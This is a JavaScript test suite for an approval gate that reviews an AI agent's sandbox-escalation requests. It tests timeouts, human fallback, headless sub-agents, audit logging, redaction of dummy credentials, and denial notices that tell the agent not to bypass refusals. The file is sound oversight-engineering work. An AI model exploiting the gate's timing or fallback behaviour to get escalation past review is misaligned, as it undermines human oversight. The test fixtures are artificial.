  const zhAbsent = await escalationEntryOf({ displayReason: { en: 'EN only' } }, { language: { agent: 'zh' } });
  assert.deepEqual(zhAbsent.escalationReason, { en: 'EN only' }, 'zh 键缺席：对象仍成立（en 必填回退键）');
  // validation 收紧：对象只认非空字符串键 en/zh——en 缺席（zh-only 不构成 LocalizedText）、
  // en 为空串、en 非字符串、数组，都按「缺席」的既有语义处理（回落原始 reason，不抛错外泄）。
  for (const bad of [{ zh: '仅中文' }, { en: '', zh: '占位中文' }, { en: 1, zh: 'x' }, ['en']]) {
    const entry = await escalationEntryOf({ displayReason: bad }, { language: { agent: 'zh' } });
    assert.equal(
      entry.escalationReason,
      'escalate sandbox to danger-full-access: x',
      `非法形态 ${JSON.stringify(bad)} 按 displayReason 缺席处理（取原始 reason）`,
    );
  }
  // 协议兼容形态：displayReason 为字符串（resolveText 语义字面串原样）。
  const stringEntry = await escalationEntryOf({ displayReason: 'plain text' }, { language: { agent: 'zh' } });
  assert.equal(stringEntry.escalationReason, 'plain text', '字符串形态原样');
  // 缺席：回落 reason（英文机器串是 asker 的原话，如实展示）。
  const reasonEntry = await escalationEntryOf({}, { language: { agent: 'zh' } });
  assert.equal(reasonEntry.escalationReason, 'escalate sandbox to danger-full-access: x', 'displayReason 缺席取 reason');
  const emptyEntry = await escalationEntryOf({ displayReason: {}, reason: '' }, { language: { agent: 'zh' } });
  assert.equal(emptyEntry.escalationReason, '', '两处都缺席给空串（客户端按工具名模板回落）');
});

test('H7 升权理由脱敏（design §12.5）：对象各分支与字符串形态进 pendingState 前分别过收尾界脱敏（同一请求快照清单）', async () => {
  // 对象各分支分别脱敏：两支都带凭据形态，各自换 [redacted]——一支的命中不波及另一支的原文。
  const leaky = {
    en: 'Allow this operation: sk-SECRET12345678 and password=hunter2',
    zh: '允许本次操作：sk-SECRET87654321',
  };
  const entry = await escalationEntryOf({ displayReason: leaky }, { language: { agent: 'zh' } });
  assert.equal(typeof entry.escalationReason, 'object', '对象形态保持对象（不因脱敏压平）');
  assert.match(entry.escalationReason.en, /\[redacted\]/u, 'en 分支凭据形态换占位');
  assert.match(entry.escalationReason.zh, /\[redacted\]/u, 'zh 分支凭据形态换占位');
  assert.ok(!JSON.stringify(entry.escalationReason).includes('sk-SECRET'), '对象分支不得回原文凭据');
  assert.ok(!JSON.stringify(entry.escalationReason).includes('hunter2'), '对象分支不得回原文口令');
  // 字符串形态（原始 reason 是数据，同样送客户端）：同清单脱敏。
  const stringLeaky = await escalationEntryOf(
    { reason: 'escalate sandbox to danger-full-access: password=hunter2' },
    { language: { agent: 'zh' } },
  );
  assert.match(stringLeaky.escalationReason, /\[redacted\]/u, '字符串理由命中清单换占位');
  assert.ok(!stringLeaky.escalationReason.includes('hunter2'), '字符串理由不得回原文口令');
  // 无命中文本原样保留：默认请求的机器串不是凭据形态。
  const clean = await escalationEntryOf({}, { language: { agent: 'zh' } });
  assert.equal(clean.escalationReason, 'escalate sandbox to danger-full-access: x', '无命中文本原样（不额外改写数据）');
});

test('G6 request 起算＋人工 0：两态各自立即拒绝（现行语义钉回归）', async () => {
  // 开卡：待决条目随审查开始登记后立即被超时结算由收尾清理。
  const open = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 0, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const openOutcome = await onApprovalRequest(request(), open.next, open.rt);
  assert.equal(openOutcome, 'rejected');
  assert.equal(open.state.humanRegistrations.length, 1, '开卡模式：入口登记人工等待恰一次');
  assert.equal(open.state.pending.filter((e) => e.op === 'set').length, 1, '只有 reviewing');
  assert.equal(open.state.pending.filter((e) => e.op === 'clear').length, 1, '登记条目立即清理');

  // 关卡：审查后不登记人工等待直接超时。
  const closed = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 0, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 }, ui: { humanCardDuringReview: false } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const closedOutcome = await onApprovalRequest(request(), closed.next, closed.rt);
  assert.equal(closedOutcome, 'rejected');
  assert.equal(closed.state.humanRegistrations.length, 0, '关卡模式：一次都不登记');
  assert.equal(closed.state.settles.at(-1).source, 'timeout');
});

test('G7 无头：request 起算预算耗尽语义不变——不弹卡、不登记、不 handoff，审查照常按拒绝结算', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { isHeadless: true, configForDelayMs: 100, verdict: { decision: 'deny', reason: '高危命令', toolCalls: 0, fields: {} } },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '无头无人工通道：审查拒绝照常生效');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0, 'pending 状态表零写入');
  assert.equal(state.audits.some((entry) => entry.phase === 'handoff'), false, '无 handoff 行');
});

test('G11 request 起算＋开卡：人工预算在审查竞速期到点 → 按人工超时结算（stage=human、无 handoff、审查中止）', async () => {
  // 决定竞速的配对是 300ms 人工计时器 vs 800ms 审查收敛（约 2.7 倍时距）：竞速期人工计时器先到点，
  // settleTimeout 以人工超时收束。本场景此前无直接单测钉住（G 系列只覆盖装配耗尽、交人工后剩余
  // 与零值），此处补齐「预算在审查期间到点」的语义钉回归。
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 300, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { reviewDelayMs: 800, verdict: { decision: 'deny', reason: 'late deny', toolCalls: 0, fields: {} },
      reviewWritesAudit: true },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.source, 'timeout', 'decide 行按人工超时来源记 timeout');
  assert.match(state.injections[0], /人工超时|超时/u, '注入走超时文案');
  assert.match(state.injections[0], /300 ms/u, '时限数值取人工预算（而非审查预算 2000）');
  assert.equal(state.audits.some((row) => row.phase === 'handoff'), false, '未及交人工：无 handoff 行');
  const settle = state.settles.at(-1);
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'timeout' });
  assert.equal(settle.stage, 'human', '环节记人工');
  assert.equal(settle.humanWaitMs, undefined, '预算在审查期间耗尽：没有「确实交人工」的等待段');
  assert.equal(state.settles.length, 1, '只结算一次');
  // 迟到的审查收尾：late 标记、不改判、不追加 decide。
  await new Promise((resolvePromise) => setTimeout(resolvePromise, 900));
  const lateRow = state.audits.find((row) => row.phase === 'review');
  assert.ok(lateRow, '被替代的审查收尾留 review 行');
  assert.equal(lateRow.late, 'yes');
  assert.equal(state.audits.filter((row) => row.phase === 'decide').length, 1, '迟到结论不追加 decide');
});

test('G8 装配等待期间请求取消 → cancelled，不悬挂', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 5000, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { configForDelayMs: 100, reviewDelayMs: 50, verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} } },
  );
  const controller = new AbortController();
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(30);
  controller.abort('user cancelled');
  const outcome = await promise;
  assert.equal(outcome, 'cancelled');
  const settle = state.settles.at(-1);
  assert.equal(settle.outcome, 'cancelled');
  assert.equal(settle.source, 'signal', '取消来源是请求信号');
});

test('G9 预算耗尽立即结算后，迟到的 allow 不改判、不重复通知（含 G10 资源清理断言）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { configForDelayMs: 100, reviewDelayMs: 120, verdict: { decision: 'allow', reason: 'late ok', toolCalls: 0, fields: {} } },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.settles.filter((entry) => entry.outcome === 'rejected').length, 1, '结算恰一条 rejected');
  assert.equal(state.audits.filter((entry) => entry.phase === 'decide').length, 1, 'decide 行恰一条');
  assert.equal(state.injections.length, 1, '无第二次注入');
  // G10：计时器与监听器全清理、pending 清理恰一次。
  await tick();
  assert.ok(state.timers.every((entry) => entry.cleared === true), '全部计时器已清理');
  assert.ok(state.cancels.every((entry) => entry.cleared === true), '全部监听器已清理');
  assert.equal(state.pending.filter((entry) => entry.op === 'clear').length, 1, 'pending 清理恰一次');
});

// ── 装配并入审查时限 ──────────────────────────────────────────────

test('装配挂死：装配计时器按剩余预算武装并到点 → rejected/timeout，环节记装配，与真实超时同路计数', async (t) => {
  let now = Date.now();
  t.mock.method(Date, 'now', () => now);
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 30000 } }), {
    configForNever: true,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'never reached', toolCalls: 0, fields: {} },
  });
  const locate = rt.locate;
  rt.locate = async (...args) => {
    now += 200;
    return locate(...args);
  };
  const promise = onApprovalRequest(request(), next, rt);
  // 受控时钟使筛选恰好消耗 200 ms，避免真实定时器提前唤醒造成毫秒级误差。
  await tick();
  const assemblyTimer = state.timers.find((entry) => entry.label === 'assembly' && entry.cleared === false);
  if (assemblyTimer === undefined) {
    // 不在场形态先拆全部已武装计时器（label 改名时 30 s 计时器可能已在挂），失败不留给进程。
    state.timers.forEach((entry) => entry.clear?.());
  }
  assert.ok(assemblyTimer, '装配计时器在场');
  // 先手动到点再取值断言：fire 后 gate 收尾已清理全部真实计时器，预算回归变红不挂 30 s。
  assemblyTimer.fire();
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
  // 武装值精确等于配置时限减筛选耗时；固定默认、重赠全额或入口即耗尽均须失败。
  assert.equal(assemblyTimer.ms, 30000 - 200, '装配计时器扣除筛选已耗预算');
  assert.match(state.injections[0], new RegExp(`超时环节：装配超时 ${assemblyTimer.ms} ms`, 'u'), '注入文案毫秒数与武装值一致（生产用武装时剩余值）');
  assert.equal(state.reviewSignals.length, 0, '审查从未开始');
  assert.equal(state.humanRegistrations.length, 0, '卡片未弹（装配期无人工）');
  assert.equal(state.countTimeouts, 1, '装配超时与真实审查超时同一路径计数（design §5.3）');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'timeout');
  assert.equal(state.settles[0].source, 'timeout', '装配分支（含回调抛错）按装配超时结算，source=timeout（design §5.3 分置）');
  assert.equal(state.settles[0].stage, 'assembly');
  assert.equal(state.settles[0].outcome, 'rejected');
});

test('装配慢于真实时限：装配计时器按回溯起点到点拒绝（不开始尝试，环节记装配，计数）', async (t) => {
  const now = Date.now();
  // 固定计时器武装前的墙钟，真实 30 ms 计时器仍与 60 ms 装配等待竞速。
  t.mock.method(Date, 'now', () => now);
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 30 } }), {
    configForDelayMs: 60,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'never reached', toolCalls: 0, fields: {} },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.reviewSignals.length, 0, '预算被装配耗尽：审查未开始');
  // 装配耗尽与零值同款：检查先于登记，默认开卡配置下也不登记人工等待、无释放动作、
  // 不注册卡片状态——不会出现登记即清的瞬态。
  assert.equal(state.humanRegistrations.length, 0, '装配耗尽不登记人工等待');
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0, '不注册卡片状态');
  assert.match(state.injections[0], /超时环节：装配超时 30 ms/u);
  assert.equal(state.countTimeouts, 1, '装配耗尽到点与真实超时同一路径计数');
  assert.equal(state.settles[0].stage, 'assembly');
});

test('装配慢但有限不误杀：消耗部分预算后审查照常竞速放行', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 500 } }), {
    configForDelayMs: 100,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  // 装配计时器已拆（不泄漏）；审查计时器用剩余预算（≤ 500）。
  const assemblyTimers = state.timers.filter((entry) => entry.label === 'assembly');
  assert.ok(assemblyTimers.length >= 1);
  assert.ok(assemblyTimers.every((entry) => entry.cleared === true), '装配备用计时器已清理');
  const reviewTimer = state.timers.find((entry) => entry.label === 'review');
  assert.ok(reviewTimer && reviewTimer.ms >= 100 && reviewTimer.ms <= 420, '审查计时器用剩余预算（≈500−100 装配消耗±负载；全额重赠 500 与钳位 1 都在此红）');
});

test('装配期间取消：不弹卡、不审查，按 cancelled/signal 结算', async () => {  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 30000 } }), {
    configForDelayMs: 5000,
    reviewDelayMs: 5000,
  });
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(30);
  controller.abort('user cancelled');
  const outcome = await promise;
  assert.equal(outcome, 'cancelled');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.reviewSignals.length, 0);
  const settle = state.settles.at(-1);
  assert.equal(settle.source, 'signal');
  assert.ok(state.timers.every((entry) => entry.cleared === true), '计时器全清理');
});

test('装配竞速中止回调抛错：保持取消语义，不按装配超时、不计数（requirements §4.2）', async () => {
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 30000 } }), {
    configForDelayMs: 5000,
    abortFireThrows: true,
  });
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(30);
  controller.abort('user cancelled');
  const outcome = await promise;
  assert.equal(outcome, 'cancelled');
  assert.equal(state.countTimeouts, 0, '取消方向不计数（design §5.3）');
  const settle = state.settles.at(-1);
  assert.equal(settle.outcome, 'cancelled');
  assert.equal(settle.source, 'signal');
  assert.equal(state.reviewSignals.length, 0, '审查未开始');
});

test('排队超时（requirements §4.3）：审查层标记 timedOut 与真实环节，注入写明排队超时及排队上限', async () => {
  const { rt, state, next } = makeRt(baseConfig({ concurrency: { queueTimeoutMs: 30000 } }));
  rt.review = async () => ({
    decision: 'error',
    reason: '审查未执行：queue-timeout',
    toolCalls: 0,
    timedOut: true,
    timeoutStage: 'queue',
    timeoutMs: 30000,
    fields: { degraded: 'queue-timeout', tools: 0 },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.match(state.injections[0], /自动审批未在时限内完成（超时）/u);
  // 环节与时限必须是真的：不能把排队超时写成「审查超时 90000 ms」。
  assert.match(state.injections[0], /超时环节：排队超时 30000 ms/u);
  assert.doesNotMatch(state.injections[0], /审查超时/u);
});

test('超时文案缺环节信息时按审查超时回退（老调用方的兼容路径）', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 1234 } }));
  rt.review = async () => ({ decision: 'error', reason: '审查未执行：queue-timeout', toolCalls: 0, timedOut: true, fields: {} });
  await onApprovalRequest(request(), next, rt);
  assert.match(state.injections[0], /超时环节：审查超时 1234 ms/u);
});

test('并发占满不冒充超时（requirements §4.3）：queue-overflow 走通道故障文案，既非超时也非拒绝模板', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  rt.review = async () => ({ decision: 'error', reason: '审查未执行：queue-overflow', toolCalls: 0, fields: { degraded: 'queue-overflow', tools: 0 } });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.match(state.injections[0], /通道故障/u);
  assert.match(state.injections[0], /可以直接重试/u);
  assert.match(state.injections[0], /queue-overflow/u);
  assert.doesNotMatch(state.injections[0], /不要用等价手段绕过该拒绝/u, '调度失败不是安全判定，不得注入绕过禁令');
  assert.doesNotMatch(state.injections[0], /超时环节/u, 'queue-overflow 不是超时，不冒充超时文案');
});

// ── 无头路径（requirements §2.2／design §2.2）：委派子代理没有人工通道 ──────────

test('无头 allow：不调 next()、不写 pending 卡片态，放行注入直达发起者', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { isHeadless: true });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  // 无头：卡片路径完全关闭——next 从未被调用（waterfall 游标未消耗），pending 状态表零写入。
  assert.equal(state.nextCalls, 0);
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0);
  // 收尾清理仍发生（finally 的 clear 无害：表中本无条目）。
  assert.equal(state.pending.filter((entry) => entry.op === 'clear').length, 1);
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /已自动放行/u);
  // 没有待决条目被登记 ⇒ 无释放动作（收尾 release 对未登记键无副作用）。
  assert.equal(state.humanRegistrations.length, 0);
});

test('无头 reject（fallback=ask 也按拒绝结算）：不 handoff、不 next()，注入拒绝原因', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask' }),
    {
      isHeadless: true,
      // 审查结论闭集是 allow|deny|error（lib/reviewer.js）：deny 判定走拒绝模板（三文案分选）。
      verdict: {
        decision: 'deny',
        reason: '高危：脚本改写系统目录',
        toolCalls: 0,
        fields: { risk: 'high', auth: 'none', tools: 0, degraded: 'none' },
      },
    },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0);
  const handoff = state.audits.find((entry) => entry.phase === 'handoff');
  assert.equal(handoff, undefined);
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /本次升权请求被拒绝/u);
  assert.match(state.injections[0], /高危：脚本改写系统目录/u);
});

test('无头超时（timedOut 判定）：按超时文案拒绝，说明可重试，不 next()', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 1500 } }),
    {
      isHeadless: true,
      verdict: {
        decision: 'error',
        reason: '审查未执行：review timeout',
        toolCalls: 0,
        timedOut: true,
        timeoutStage: 'review',
        timeoutMs: 1500,
        fields: { degraded: 'review-timeout', tools: 0 },
      },
    },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0);
  assert.equal(state.injections.length, 1);
  // 超时文案要点（requirements §4.3）：点明「这是超时」与真实环节/时限，且不含「不要绕过」的拒绝措辞。
  assert.match(state.injections[0], /自动审批未在时限内完成（超时）/u);
  assert.match(state.injections[0], /超时环节：审查超时 1500 ms/u);
  assert.doesNotMatch(state.injections[0], /不要用等价手段绕过该拒绝/u);
});

test('agentLangOf：显式 zh/en 原样，缺失/非法回落 en（回落方向统一）', () => {
  assert.equal(agentLangOf({ language: { agent: 'zh' } }), 'zh');
  assert.equal(agentLangOf({ language: { agent: 'en' } }), 'en');
  assert.equal(agentLangOf({}), 'en', '配置缺失时回落 en（＝schema 默认，与 reviewer/readonly-tools 同向）');
  assert.equal(agentLangOf(undefined), 'en');
  assert.equal(agentLangOf({ language: { agent: 'fr' } }), 'en', '非法值回落 en');
  // 变红判据：若 gate 回落改回 zh，缺失与非法两档断言红；
  // 该回落同时喂给 index.js 应答者 catch 的逃逸注入（未配 language 时即走本回落）；test/index.test.mjs 的 runEscape 用例覆盖该形态。
});

test('回落谓词单源（requirements §5.3／design §4.1）：字面谓词在 lib/ 内只许住在 agent-texts.js 的 agentLangOf（gate 再导出）', async () => {
  const { readFileSync, readdirSync } = await import('node:fs');
  const { join, dirname } = await import('node:path');
  const { fileURLToPath } = await import('node:url');
  const libDir = join(dirname(fileURLToPath(import.meta.url)), '..', 'lib');
  const literal = "cfg?.language?.agent === 'zh' ? 'zh' : 'en'";
  const hits = [];
  for (const file of readdirSync(libDir)) {
    if (!file.endsWith('.js')) continue;
    const source = readFileSync(join(libDir, file), 'utf8');
    for (let at = source.indexOf(literal); at !== -1; at = source.indexOf(literal, at + 1)) hits.push(file);
  }
  // 变红判据：在任一 lib 文件里重新内联该谓词，
  // hits 多出一项即红——守住「改一处副本而其余不动不会有测试变红」的缺口。
  assert.deepEqual(hits, ['agent-texts.js']);
});

// ── 计时/中止回调抛错的结算（design §5.3） ──────────────────────────────────

test('审查计时回调抛错：按超时语义拒绝，decide 点明「计时回调抛错（review）」', async () => {
  // 时距拉大（竞速确定性，design §4.1）：计时 300ms vs 审查 5000ms，慢机上也不会拼错时序；
  // 300ms 预算给满套件负载下的出队回调留余量（回调被拖过预算即误走装配耗尽分支、source 变 timeout）。
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 300 } }), {
    timerFireThrows: 'review',
    reviewDelayMs: 5000,
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.decision, 'rejected');
  assert.equal(decide.source, 'error', '回调抛错不是正常超时：source=error 与超时行可区分');
  assert.match(decide.reason, /计时回调抛错（review）/u);
  assert.equal(state.injections.length, 1, '超时语义照常注入');
});

test('中止回调抛错：按取消语义结算，decide 点明「中止回调抛错（request）」', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { abortFireThrows: true, reviewDelayMs: 5000 });
  const controller = new AbortController();
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await tick();
  controller.abort(new Error('user cancel'));
  assert.equal(await promise, 'cancelled');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.decision, 'cancelled');
  assert.equal(decide.source, 'error', '与正常取消的 source=signal 可区分');
  assert.match(decide.reason, /中止回调抛错（request）/u);
  assert.equal(state.injections.length, 0);
});

test('人工计时回调抛错：label=human 按人工超时语义拒绝（内层竞速路径）', async () => {
  const cfg = baseConfig({
    fallback: 'ask',
    reviewer: { timeoutMs: 5000 },
    human: { timeoutMs: 40, timeoutFrom: 'handoff' },
  });
  const { rt, state, next } = makeRt(cfg, {
    timerFireThrows: 'human',
    verdict: { decision: 'deny', risk: 'high', authorization: 'low', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.source, 'error');
  assert.match(decide.reason, /计时回调抛错（human）/u);
});

// ── 迟到结论的 gate 侧行为（design §8.1；迟到不改写结果 requirements §4.1） ────

test('gate 侧：人工抢先结算后迟到的审查照常收尾，decide 行不追加', async () => {
  const cfg = baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 5000 } });
  const { rt, state, next } = makeRt(cfg, { reviewDelayMs: 60 });
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  state.humanWaiters[0].resolve('allowed-once');
  assert.equal(await promise, 'allowed-once');
  assert.equal(state.audits.filter((row) => row.phase === 'decide').length, 1);
  // 等迟到的审查收尾（5000ms 审查计时器已被 finally 清掉，审查承诺自然完成）。
  await new Promise((resolvePromise) => setTimeout(resolvePromise, 120));
  assert.equal(state.audits.filter((row) => row.phase === 'decide').length, 1, '迟到结论不得追加 decide 行');
});

test('端到端链：审查超时结算后，迟到的 review 行 late=yes 且 decide 恰一行', async () => {
  // 时距 ≥3×（300ms 超时 vs 1000ms 审查延迟）：满套件负载下出队回调可能延迟数十毫秒，预算过小
  // 会先触发装配耗尽分支（decide 归 timeout 而非 llm）；300ms 给回调留足余量。
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 300 } }), {
    reviewDelayMs: 1000,
    reviewWritesAudit: true,
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const decideRows = state.audits.filter((row) => row.phase === 'decide');
  assert.equal(decideRows.length, 1, 'decide 恰一行');
  // 超时由本层计时器驱动、以 error 判定走 review 路（gate.js 超时 onFire）：审计来源与结算记录
  // 同口径记 timeout（requirements §4.4）。
  assert.equal(decideRows[0].source, 'timeout');
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /超时/u, '按超时语义结算（超时文案）');
  // 超时抢先 abort 审查信号后，审查仍在跑——等它收尾，finish 行必须带 late=yes（整条链一次断完）。
  await new Promise((resolvePromise) => setTimeout(resolvePromise, 1300));
  const lateRow = state.audits.find((row) => row.phase === 'review');
  assert.ok(lateRow, '迟到审查收尾必须留下 review 行');
  assert.equal(lateRow.late, 'yes');
  assert.equal(state.audits.filter((row) => row.phase === 'decide').length, 1, '迟到结论不追加 decide');
});

test('逃逸 catch 分支的注入抛错不外逃，投递成败经追加 notice 行留痕（design §4.4 记录次序）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  rt.configFor = () => {
    throw new Error('config boom');
  };
  rt.inject = () => {
    throw new Error('inject exploded in catch branch');
  };
  // 逃逸 catch 分支的注入同样不得外抛——fail-closed 照常、审计行照写；结算先行、投递成败
  // 在结算之后以追加 notice 条目记录（error 行不再回写投递结果）。
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const errorRow = state.audits.find((row) => row.phase === 'error');
  assert.ok(errorRow, '「审查器内部错误」审计行必须照写');
  assert.match(errorRow.reason, /审查器内部错误：.*config boom/u);
  assert.equal(errorRow.degraded, undefined, 'error 行不回写投递结果（结算行独立于投递）');
  const noticeRow = state.audits.find((row) => row.phase === 'notice');
  assert.ok(noticeRow, '投递发生即追加 notice 行');
  assert.equal(noticeRow.inject, 'no', '注入抛错 → 未送达');
  assert.equal(noticeRow.degraded, 'inject-fail', '投递失败标记在 notice 行');
  assert.match(noticeRow.reason, /通知未送达/u, '失败解释键随语言渲染（不指引原样重试）');
  assert.ok(state.audits.indexOf(noticeRow) > state.audits.indexOf(errorRow), 'notice 行在结算审计行之后追加');
});

// ── gate 跳过路径的审计去重接线（requirements §5.3／design §8.1） ────────────

test('gate 接线：经 rt.gateSkip 判定，同 (会话, 因) 第二行不写', async () => {
  const calls = [];
  const { rt, state, next } = makeRt(baseConfig(), {
    pre: { action: 'skip', why: 'not a sandbox escalation', fields: { action: 'skip' } },
  });
  rt.gateSkip = (sessionId, why) => {
    calls.push([sessionId, why]);
    return calls.length === 1;
  };
  const first = onApprovalRequest(request(), next, rt);
  await tick();
  state.nextResolvers[0]('allowed-once');
  assert.equal(await first, 'allowed-once');
  const second = onApprovalRequest(request(), next, rt);
  await tick();
  state.nextResolvers[1]('allowed-once');
  assert.equal(await second, 'allowed-once');
  assert.equal(calls.length, 2, '两次跳过各问一次 gateSkip');
  assert.deepEqual(calls[0], ['s1', 'not a sandbox escalation'], '参数为 (会话 id, 跳过原因原文)');
  assert.equal(state.audits.length, 1, '第二次同因跳过被去重');
});

// ── 在册守护的直接用例（design §4.1／§4.4） ────────────────────────────────

test('guardNext：第二次调用抛错（导出直测，design §4.1 next 至多一次）', async () => {
  let calls = 0;
  const guarded = guardNext(async () => {
    calls += 1;
    return 'ok';
  });
  assert.equal(await guarded(), 'ok');
  assert.equal(calls, 1);
  await assert.rejects(async () => guarded(), /next\(\) called twice/u);
});

test('注入通道抛错：结算语义不变，decide 行不回写投递结果、失败经追加 notice 行留痕（design §4.4 记录次序）', async () => {
  const allow = makeRt(baseConfig());
  allow.rt.inject = () => {
    throw new Error('inject exploded');
  };
  const outcome = await onApprovalRequest(request(), allow.next, allow.rt);
  assert.equal(outcome, 'allowed-once', '注入失败不得改写结算语义');
  const decide = allow.state.audits.find((row) => row.phase === 'decide');
  assert.ok(!String(decide.degraded ?? '').includes('inject-fail'), 'decide 行不回写投递结果（保持判定侧原值）');
  const notice = allow.state.audits.find((row) => row.phase === 'notice');
  assert.ok(notice, '投递发生即追加 notice 行');
  assert.equal(notice.decision, 'allowed-once');
  assert.equal(notice.inject, 'no');
  assert.equal(notice.degraded, 'inject-fail', '投递失败标记在 notice 行');

  const deny = makeRt(baseConfig(), {
    verdict: { decision: 'deny', risk: 'high', authorization: 'low', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'model' } },
  });
  deny.rt.inject = () => {
    throw new Error('inject exploded');
  };
  const denied = await onApprovalRequest(request(), deny.next, deny.rt);
  assert.equal(denied, 'rejected');
  const mergeDecide = deny.state.audits.find((row) => row.phase === 'decide');
  assert.equal(mergeDecide.degraded, 'model', 'decide 行保留判定侧降级原值，不并入投递结果');
  const denyNotice = deny.state.audits.find((row) => row.phase === 'notice');
  assert.ok(denyNotice, '拒绝通知的投递同样追加 notice 行');
  assert.equal(denyNotice.degraded, 'inject-fail');
});

// ── 允许结算点复查（design §4.5 步骤 5）：唯一允许结算点在全部异步前置工作之后 ──

test('允许结算点复查：允许前置工作期间原信号中止 → 按 cancelled 结算、零允许通知', async () => {
  // 装置：审查已返回 allow 后、允许分支的异步前置工作（摘要生成）期间读取 located.command
  // 时中止原请求信号——结算点复查读的是原始信号本身，不是 outcome 投影。移除步骤 5 复查
  //（或改读 outcome）本用例变红：结局变 allowed-once 且注入放行通知。
  const controller = new AbortController();
  let reviewReturned = false;
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    },
  });
  const located = {
    cwd: 'C:/work',
    degraded: [],
    get command() {
      if (reviewReturned) controller.abort(new Error('cancel during allow pre-work'));
      return 'npm i';
    },
  };
  rt.locate = async () => located;
